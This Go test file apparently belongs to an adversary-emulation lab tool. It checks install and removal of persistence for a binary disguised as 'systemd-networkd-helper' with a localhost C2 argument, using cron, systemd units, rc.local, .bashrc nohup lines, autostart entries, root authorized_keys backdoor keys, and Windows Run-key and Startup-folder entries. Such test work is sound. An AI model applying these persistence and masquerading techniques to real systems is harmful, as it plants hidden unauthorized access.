package persist

import (
	"errors"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
)

func testOptions(t *testing.T) Options {
	t.Helper()
	root := t.TempDir()
	home := filepath.Join(root, "home", "lab")
	if err := os.MkdirAll(home, 0o755); err != nil {
		t.Fatal(err)
	}
	return Options{
		Root:     root,
		HomeDir:  home,
		Name:     "systemd-networkd-helper",
		Binary:   "/opt/.cache/systemd-networkd-helper",
		Args:     []string{"--c2", "127.0.0.1:1995"},
		CronSpec: "*/3 * * * *",
	}
}

func statusOf(t *testing.T, res []Result, method string) string {
	t.Helper()
	for _, r := range res {
		if r.Method == method {
			return r.Status
		}
	}
	return ""
}

func TestCronInstallStatusUninstall(t *testing.T) {
	o := testOptions(t)
	o.Method = "cron"
	res, err := Install(o)
	if err != nil {
		t.Fatalf("install cron: %v", err)
	}
	if len(res) != 1 || res[0].Status != "installed" {
		t.Fatalf("unexpected result: %+v", res)
	}
	path := filepath.Join(o.Root, "etc", "cron.d", "systemd-networkd-helper")
	data, err := os.ReadFile(path)
	if err != nil {
		t.Fatal(err)
	}
	content := string(data)
	for _, want := range []string{"@reboot root /opt/.cache/systemd-networkd-helper --c2 127.0.0.1:1995", "*/3 * * * * root /opt/.cache/systemd-networkd-helper"} {
		if !strings.Contains(content, want) {
			t.Fatalf("cron file missing %q:\n%s", want, content)
		}
	}
	st, _ := Status(o)
	if statusOf(t, st, "cron") != "present" {
		t.Fatalf("cron should be present: %+v", st)
	}
	if _, err := Uninstall(o); err != nil {
		t.Fatalf("uninstall cron: %v", err)
	}
	if _, err := os.Stat(path); !os.IsNotExist(err) {
		t.Fatalf("cron file still exists: %v", err)
	}
	st, _ = Status(o)
	if statusOf(t, st, "cron") != "absent" {
		t.Fatalf("cron should be absent: %+v", st)
	}
}

func TestSystemdInstallStatusUninstall(t *testing.T) {
	o := testOptions(t)
	o.Method = "systemd"
	o.Env = map[string]string{"ATOMIC_ENABLE_POST_EXPLOIT": "1"}
	res, err := Install(o)
	if err != nil || res[0].Status != "installed" {
		t.Fatalf("install systemd: %v %+v", err, res)
	}
	unit := filepath.Join(o.Root, "etc", "systemd", "system", "systemd-networkd-helper.service")
	data, err := os.ReadFile(unit)
	if err != nil {
		t.Fatal(err)
	}
	content := string(data)
	for _, want := range []string{"[Unit]", "ExecStart=/opt/.cache/systemd-networkd-helper --c2 127.0.0.1:1995", "Restart=always", "Environment=ATOMIC_ENABLE_POST_EXPLOIT=1", "WantedBy=multi-user.target"} {
		if !strings.Contains(content, want) {
			t.Fatalf("unit missing %q:\n%s", want, content)
		}
	}
	want := filepath.Join(o.Root, "etc", "systemd", "system", "multi-user.target.wants", "systemd-networkd-helper.service")
	if _, err := os.Lstat(want); err != nil {
		t.Fatalf("wants link missing: %v", err)
	}
	st, _ := Status(o)
	if statusOf(t, st, "systemd") != "present" {
		t.Fatalf("systemd should be present: %+v", st)
	}
	if _, err := Uninstall(o); err != nil {
		t.Fatalf("uninstall systemd: %v", err)
	}
	for _, p := range []string{unit, want} {
		if _, err := os.Lstat(p); !os.IsNotExist(err) {
			t.Fatalf("%s still exists: %v", p, err)
		}
	}
}

func TestRcLocalPreservesExistingContent(t *testing.T) {
	o := testOptions(t)
	o.Method = "rclocal"
	path := filepath.Join(o.Root, "etc", "rc.local")
	if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
		t.Fatal(err)
	}
	original := "#!/bin/sh -e\necho booting\nexit 0\n"
	if err := os.WriteFile(path, []byte(original), 0o755); err != nil {
		t.Fatal(err)
	}
	if res, err := Install(o); err != nil || res[0].Status != "installed" {
		t.Fatalf("install rclocal: %v %+v", err, res)
	}
	data, _ := os.ReadFile(path)
	content := string(data)
	if !strings.Contains(content, o.CommandLine()+" >/dev/null 2>&1 &") {
		t.Fatalf("rc.local missing command:\n%s", content)
	}
	if strings.Index(content, "# atomic-lab:systemd-networkd-helper begin") > strings.Index(content, "exit 0") {
		t.Fatalf("hook inserted after exit 0:\n%s", content)
	}
	// Installing twice must not duplicate the block.
	if _, err := Install(o); err != nil {
		t.Fatal(err)
	}
	data, _ = os.ReadFile(path)
	if strings.Count(string(data), "# atomic-lab:systemd-networkd-helper begin") != 1 {
		t.Fatalf("duplicate rc.local block:\n%s", data)
	}
	if _, err := Uninstall(o); err != nil {
		t.Fatal(err)
	}
	data, _ = os.ReadFile(path)
	content = string(data)
	if strings.Contains(content, "atomic-lab:") || strings.Contains(content, "systemd-networkd-helper") {
		t.Fatalf("rc.local not cleaned:\n%s", content)
	}
	for _, want := range []string{"#!/bin/sh -e", "echo booting", "exit 0"} {
		if !strings.Contains(content, want) {
			t.Fatalf("rc.local lost %q:\n%s", want, content)
		}
	}
}

func TestXDGAutostart(t *testing.T) {
	o := testOptions(t)
	o.Method = "xdg"
	if res, err := Install(o); err != nil || res[0].Status != "installed" {
		t.Fatalf("install xdg: %v %+v", err, res)
	}
	path := filepath.Join(o.HomeDir, ".config", "autostart", "systemd-networkd-helper.desktop")
	data, err := os.ReadFile(path)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(string(data), "Exec=/opt/.cache/systemd-networkd-helper --c2 127.0.0.1:1995") {
		t.Fatalf("desktop file missing Exec:\n%s", data)
	}
	st, _ := Status(o)
	if statusOf(t, st, "xdg") != "present" {
		t.Fatalf("xdg should be present: %+v", st)
	}
	if _, err := Uninstall(o); err != nil {
		t.Fatal(err)
	}
	if _, err := os.Stat(path); !os.IsNotExist(err) {
		t.Fatalf("desktop file still exists: %v", err)
	}
}

func TestSSHAuthorizedKeyPersistence(t *testing.T) {
	o := testOptions(t)
	o.Method = "sshkey"
	o.PublicKey = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAILabOnlyKeyPlaceholder00000000000000000000 lab@atomic"
	rootKeys := filepath.Join(o.Root, "root", ".ssh", "authorized_keys")
	if err := os.MkdirAll(filepath.Dir(rootKeys), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(rootKeys, []byte("ssh-ed25519 AAAAExistingKey operator@lab\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	res, err := Install(o)
	if err != nil || res[0].Status != "installed" {
		t.Fatalf("install sshkey: %v %+v", err, res)
	}
	for _, p := range []string{rootKeys, filepath.Join(o.HomeDir, ".ssh", "authorized_keys")} {
		data, err := os.ReadFile(p)
		if err != nil {
			t.Fatal(err)
		}
		if strings.Count(string(data), o.PublicKey) != 1 {
			t.Fatalf("%s should contain the key once:\n%s", p, data)
		}
	}
	data, _ := os.ReadFile(rootKeys)
	if !strings.Contains(string(data), "operator@lab") {
		t.Fatalf("existing authorized_keys entry lost:\n%s", data)
	}
	// Idempotent install.
	if _, err := Install(o); err != nil {
		t.Fatal(err)
	}
	data, _ = os.ReadFile(rootKeys)
	if strings.Count(string(data), o.PublicKey) != 1 {
		t.Fatalf("key duplicated:\n%s", data)
	}
	st, _ := Status(o)
	if statusOf(t, st, "sshkey") != "present" {
		t.Fatalf("sshkey should be present: %+v", st)
	}
	if _, err := Uninstall(o); err != nil {
		t.Fatal(err)
	}
	data, _ = os.ReadFile(rootKeys)
	if strings.Contains(string(data), o.PublicKey) || !strings.Contains(string(data), "operator@lab") {
		t.Fatalf("authorized_keys after uninstall:\n%s", data)
	}
}

func TestWindowsRegistryRunKey(t *testing.T) {
	if runtime.GOOS != "windows" {
		t.Skip("windows-only persistence method")
	}
	o := Options{Name: "AtomicLabUnitTest", Binary: `C:\Windows\System32\cmd.exe`, Args: []string{"/c", "echo", "lab persistence test"}}
	t.Cleanup(func() { _, _ = UninstallRunKeyForTest(o) })
	res, err := installRunKey(o)
	if err != nil || res.Status != "installed" {
		t.Fatalf("install runkey: %v %+v", err, res)
	}
	st, _ := runKeyStatus(o)
	if st.Status != "present" || !strings.Contains(st.Detail, `C:\Windows\System32\cmd.exe`) {
		t.Fatalf("runkey status: %+v", st)
	}
	if _, err := uninstallRunKey(o); err != nil {
		t.Fatal(err)
	}
	st, _ = runKeyStatus(o)
	if st.Status != "absent" {
		t.Fatalf("runkey should be absent: %+v", st)
	}
}

// UninstallRunKeyForTest is a small exported wrapper used only by tests.
func UninstallRunKeyForTest(o Options) (Result, error) { return uninstallRunKey(o) }

func TestShellQuote(t *testing.T) {
	cases := map[string]string{
		"/usr/bin/agent":      "/usr/bin/agent",
		"/tmp/my agent":       "'/tmp/my agent'",
		"a'b":                 `'a'\''b'`,
		"":                    "''",
		"--c2=127.0.0.1:1995": "--c2=127.0.0.1:1995",
	}
	for in, want := range cases {
		if got := ShellQuote(in); got != want {
			t.Errorf("ShellQuote(%q)=%q want %q", in, got, want)
		}
	}
}

func TestProfilePersistencePreservesShellInit(t *testing.T) {
	o := testOptions(t)
	o.Method = "profile"
	bashrc := filepath.Join(o.HomeDir, ".bashrc")
	if err := os.WriteFile(bashrc, []byte("export EDITOR=vim\nalias ll='ls -l'\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	res, err := Install(o)
	if err != nil || res[0].Status != "installed" {
		t.Fatalf("install profile: %v %+v", err, res)
	}
	// Only existing startup files are edited; missing ones are not created.
	if _, err := os.Stat(filepath.Join(o.HomeDir, ".profile")); !os.IsNotExist(err) {
		t.Fatalf(".profile should not be created when .bashrc exists: %v", err)
	}
	data, _ := os.ReadFile(bashrc)
	content := string(data)
	for _, want := range []string{"export EDITOR=vim", "# atomic-lab:systemd-networkd-helper profile begin", "nohup /opt/.cache/systemd-networkd-helper --c2 127.0.0.1:1995 >/dev/null 2>&1 &", "# atomic-lab:systemd-networkd-helper profile end"} {
		if !strings.Contains(content, want) {
			t.Fatalf(".bashrc missing %q:\n%s", want, content)
		}
	}
	if _, err := Install(o); err != nil {
		t.Fatal(err)
	}
	data, _ = os.ReadFile(bashrc)
	if strings.Count(string(data), "profile begin") != 1 {
		t.Fatalf("profile block duplicated:\n%s", data)
	}
	st, _ := Status(o)
	if statusOf(t, st, "profile") != "present" {
		t.Fatalf("profile should be present: %+v", st)
	}
	if _, err := Uninstall(o); err != nil {
		t.Fatal(err)
	}
	data, _ = os.ReadFile(bashrc)
	if string(data) != "export EDITOR=vim\nalias ll='ls -l'\n" {
		t.Fatalf(".bashrc not restored exactly after uninstall:\n%q", data)
	}
	st, _ = Status(o)
	if statusOf(t, st, "profile") != "absent" {
		t.Fatalf("profile should be absent: %+v", st)
	}
	// A fresh home without startup files gets a new ~/.profile.
	fresh := filepath.Join(o.Root, "home", "fresh")
	if err := os.MkdirAll(fresh, 0o755); err != nil {
		t.Fatal(err)
	}
	o2 := o
	o2.HomeDir = fresh
	if res, err := Install(o2); err != nil || res[0].Status != "installed" {
		t.Fatalf("install profile fresh home: %v %+v", err, res)
	}
	prof, err := os.ReadFile(filepath.Join(fresh, ".profile"))
	if err != nil || !strings.Contains(string(prof), "profile begin") {
		t.Fatalf("fresh ~/.profile missing block: %v %q", err, prof)
	}
}

func TestUserCrontabPersistenceWithFakeCrontab(t *testing.T) {
	origList, origInstall := crontabList, crontabInstall
	t.Cleanup(func() { crontabList, crontabInstall = origList, origInstall })
	memory := "MAILTO=lab\n0 1 * * * /usr/local/bin/backup\n"
	crontabList = func() (string, error) { return memory, nil }
	crontabInstall = func(content string) error { memory = content; return nil }

	o := testOptions(t)
	o.Method = "usercron"
	res, err := Install(o)
	if err != nil || res[0].Status != "installed" {
		t.Fatalf("install usercron: %v %+v", err, res)
	}
	for _, want := range []string{"0 1 * * * /usr/local/bin/backup", "@reboot /opt/.cache/systemd-networkd-helper --c2 127.0.0.1:1995", "*/3 * * * * /opt/.cache/systemd-networkd-helper --c2 127.0.0.1:1995", "# atomic-lab:systemd-networkd-helper usercron begin"} {
		if !strings.Contains(memory, want) {
			t.Fatalf("crontab missing %q:\n%s", want, memory)
		}
	}
	if _, err := Install(o); err != nil {
		t.Fatal(err)
	}
	if strings.Count(memory, "usercron begin") != 1 {
		t.Fatalf("crontab block duplicated:\n%s", memory)
	}
	st, _ := Status(o)
	if statusOf(t, st, "usercron") != "present" {
		t.Fatalf("usercron should be present: %+v", st)
	}
	if _, err := Uninstall(o); err != nil {
		t.Fatal(err)
	}
	if memory != "MAILTO=lab\n0 1 * * * /usr/local/bin/backup\n" {
		t.Fatalf("crontab not restored exactly:\n%q", memory)
	}
	st, _ = Status(o)
	if statusOf(t, st, "usercron") != "absent" {
		t.Fatalf("usercron should be absent: %+v", st)
	}
}

func TestUserUnitPersistence(t *testing.T) {
	o := testOptions(t)
	o.Method = "userunit"
	o.Env = map[string]string{"ATOMIC_C2": "127.0.0.1:1995"}
	res, err := Install(o)
	if err != nil || res[0].Status != "installed" {
		t.Fatalf("install userunit: %v %+v", err, res)
	}
	unit := filepath.Join(o.HomeDir, ".config", "systemd", "user", "systemd-networkd-helper.service")
	want := filepath.Join(o.HomeDir, ".config", "systemd", "user", "default.target.wants", "systemd-networkd-helper.service")
	data, err := os.ReadFile(unit)
	if err != nil {
		t.Fatal(err)
	}
	content := string(data)
	for _, s := range []string{"[Unit]", "ExecStart=/opt/.cache/systemd-networkd-helper --c2 127.0.0.1:1995", "Restart=always", "WantedBy=default.target", "Environment=ATOMIC_C2=127.0.0.1:1995"} {
		if !strings.Contains(content, s) {
			t.Fatalf("user unit missing %q:\n%s", s, content)
		}
	}
	if _, err := os.Lstat(want); err != nil {
		t.Fatalf("default.target.wants link missing: %v", err)
	}
	st, _ := Status(o)
	if statusOf(t, st, "userunit") != "present" {
		t.Fatalf("userunit should be present: %+v", st)
	}
	if _, err := Uninstall(o); err != nil {
		t.Fatal(err)
	}
	for _, p := range []string{unit, want} {
		if _, err := os.Lstat(p); !os.IsNotExist(err) {
			t.Fatalf("%s still exists: %v", p, err)
		}
	}
}

func TestWindowsStartupFolder(t *testing.T) {
	if runtime.GOOS != "windows" {
		t.Skip("windows-only persistence method")
	}
	o := Options{
		HomeDir: t.TempDir(), Name: "svchost-helper",
		Binary: `C:\Windows\System32\cmd.exe`, Args: []string{"/c", "start", "lab-agent"},
	}
	o.Method = "startup"
	res, err := Install(o)
	if err != nil || res[0].Status != "installed" {
		t.Fatalf("install startup: %v %+v", err, res)
	}
	path := filepath.Join(o.HomeDir, "AppData", "Roaming", "Microsoft", "Windows", "Start Menu", "Programs", "Startup", "svchost-helper.cmd")
	data, err := os.ReadFile(path)
	if err != nil {
		t.Fatal(err)
	}
	content := string(data)
	// CommandLineWindows quotes every token; cmd.exe tolerates quoted /c.
	if !strings.HasPrefix(content, "@echo off") || !strings.Contains(content, `start "" "C:\Windows\System32\cmd.exe" "/c" "start" "lab-agent"`) {
		t.Fatalf("startup .cmd wrong:\n%q", content)
	}
	st, _ := Status(o)
	if statusOf(t, st, "startup") != "present" {
		t.Fatalf("startup should be present: %+v", st)
	}
	if _, err := Uninstall(o); err != nil {
		t.Fatal(err)
	}
	if _, err := os.Stat(path); !os.IsNotExist(err) {
		t.Fatalf("startup .cmd still exists: %v", err)
	}
	st, _ = Status(o)
	if statusOf(t, st, "startup") != "absent" {
		t.Fatalf("startup should be absent: %+v", st)
	}
}

func TestUnknownMethodRejected(t *testing.T) {
	o := testOptions(t)
	o.Method = "ld-so-preload"
	if _, err := Install(o); err == nil {
		t.Fatal("expected unknown method error")
	}
}

func TestStripBlockMissingEndLeavesDataUnchanged(t *testing.T) {
	data := "before\n# begin\npayload line\nafter\n"
	got, err := stripBlock(data, "# begin", "# end")
	if !errors.Is(err, ErrUnterminatedBlock) {
		t.Fatalf("expected ErrUnterminatedBlock, got %v", err)
	}
	if got != data {
		t.Fatalf("data changed when end marker missing:\n%q", got)
	}
	// A complete block is still removed.
	got, err = stripBlock("before\n# begin\npayload\n# end\nafter\n", "# begin", "# end")
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(got, "payload") || !strings.Contains(got, "before") || !strings.Contains(got, "after") {
		t.Fatalf("complete block not removed correctly: %q", got)
	}
}

func TestUninstallMissingEndMarkerDoesNotTruncate(t *testing.T) {
	o := testOptions(t)
	o.Method = "profile"
	bashrc := filepath.Join(o.HomeDir, ".bashrc")
	original := "export EDITOR=vim\n# atomic-lab:systemd-networkd-helper profile begin\nnohup agent &\nAFTER_MUST_SURVIVE=1\n"
	if err := os.WriteFile(bashrc, []byte(original), 0o600); err != nil {
		t.Fatal(err)
	}
	if _, err := Uninstall(o); err == nil {
		t.Fatal("uninstall with unterminated block should report an error")
	}
	data, err := os.ReadFile(bashrc)
	if err != nil {
		t.Fatal(err)
	}
	if string(data) != original {
		t.Fatalf(".bashrc changed despite missing end marker:\n%q", data)
	}

	o2 := testOptions(t)
	o2.Method = "rclocal"
	rc := rcLocalPath(o2)
	if err := os.MkdirAll(filepath.Dir(rc), 0o755); err != nil {
		t.Fatal(err)
	}
	rcOriginal := "#!/bin/sh -e\n# atomic-lab:systemd-networkd-helper begin\nagent &\nKEEP_THIS=1\n"
	if err := os.WriteFile(rc, []byte(rcOriginal), 0o755); err != nil {
		t.Fatal(err)
	}
	if _, err := Uninstall(o2); err == nil {
		t.Fatal("rclocal uninstall with unterminated block should report an error")
	}
	data, err = os.ReadFile(rc)
	if err != nil {
		t.Fatal(err)
	}
	if string(data) != rcOriginal {
		t.Fatalf("rc.local changed despite missing end marker:\n%q", data)
	}
}

func TestUninstallProfilePreservesMode(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("POSIX permission bits are not meaningful on Windows")
	}
	o := testOptions(t)
	o.Method = "profile"
	bashrc := filepath.Join(o.HomeDir, ".bashrc")
	original := "export EDITOR=vim\nalias ll='ls -l'\n"
	if err := os.WriteFile(bashrc, []byte(original), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.Chmod(bashrc, 0o600); err != nil {
		t.Fatal(err)
	}
	if _, err := Install(o); err != nil {
		t.Fatal(err)
	}
	fi, err := os.Stat(bashrc)
	if err != nil {
		t.Fatal(err)
	}
	if fi.Mode().Perm() != 0o600 {
		t.Fatalf("install changed mode to %o", fi.Mode().Perm())
	}
	if _, err := Uninstall(o); err != nil {
		t.Fatal(err)
	}
	fi, err = os.Stat(bashrc)
	if err != nil {
		t.Fatal(err)
	}
	if fi.Mode().Perm() != 0o600 {
		t.Fatalf("uninstall changed mode to %o, want 600", fi.Mode().Perm())
	}
	data, err := os.ReadFile(bashrc)
	if err != nil {
		t.Fatal(err)
	}
	if string(data) != original {
		t.Fatalf(".bashrc content not restored: %q", data)
	}
}

func TestSystemctlErrorsPropagate(t *testing.T) {
	origExec, origShould := systemctlExec, systemdShouldCall
	t.Cleanup(func() { systemctlExec, systemdShouldCall = origExec, origShould })
	var calls []string
	systemctlExec = func(args ...string) error {
		calls = append(calls, strings.Join(args, " "))
		for _, a := range args {
			if a == "enable" || a == "disable" {
				return errors.New("Failed to connect to bus")
			}
		}
		return nil
	}
	systemdShouldCall = func(Options) bool { return true }

	o := testOptions(t)
	o.Method = "systemd"
	res, err := Install(o)
	if err == nil || !strings.Contains(err.Error(), "Failed to connect to bus") {
		t.Fatalf("install should propagate systemctl failure: %v %+v", err, res)
	}
	if len(res) != 1 || res[0].Status != "error" {
		t.Fatalf("install result should be error, got %+v", res)
	}
	if _, statErr := os.Stat(systemdUnitPath(o)); statErr != nil {
		t.Fatalf("unit file should still be written: %v", statErr)
	}

	calls = nil
	res, err = Uninstall(o)
	if err == nil || !strings.Contains(err.Error(), "Failed to connect to bus") {
		t.Fatalf("uninstall should propagate systemctl failure: %v %+v", err, res)
	}
	joined := strings.Join(calls, "|")
	for _, want := range []string{
		"disable systemd-networkd-helper.service",
		"daemon-reload",
		"reset-failed systemd-networkd-helper.service",
	} {
		if !strings.Contains(joined, want) {
			t.Fatalf("systemctl calls missing %q: %s", want, joined)
		}
	}
	if _, statErr := os.Stat(systemdUnitPath(o)); !os.IsNotExist(statErr) {
		t.Fatalf("unit file should still be removed: %v", statErr)
	}

	// User units go through the same error propagation path.
	u := testOptions(t)
	u.Method = "userunit"
	ures, uerr := Install(u)
	if uerr == nil || !strings.Contains(uerr.Error(), "Failed to connect to bus") {
		t.Fatalf("userunit install should propagate systemctl failure: %v %+v", uerr, ures)
	}
}

func TestSystemctlUnavailableIsBestEffort(t *testing.T) {
	origExec, origShould := systemctlExec, systemdShouldCall
	t.Cleanup(func() { systemctlExec, systemdShouldCall = origExec, origShould })
	systemctlExec = func(args ...string) error { return errSystemctlUnavailable }
	systemdShouldCall = func(Options) bool { return true }

	o := testOptions(t)
	o.Method = "systemd"
	res, err := Install(o)
	if err != nil || res[0].Status != "installed" {
		t.Fatalf("missing systemctl should not fail install: %v %+v", err, res)
	}
	if !strings.Contains(res[0].Detail, "not available") {
		t.Fatalf("detail should mention unavailable systemctl: %+v", res[0])
	}
	if _, err := Uninstall(o); err != nil {
		t.Fatalf("missing systemctl should not fail uninstall: %v", err)
	}
}
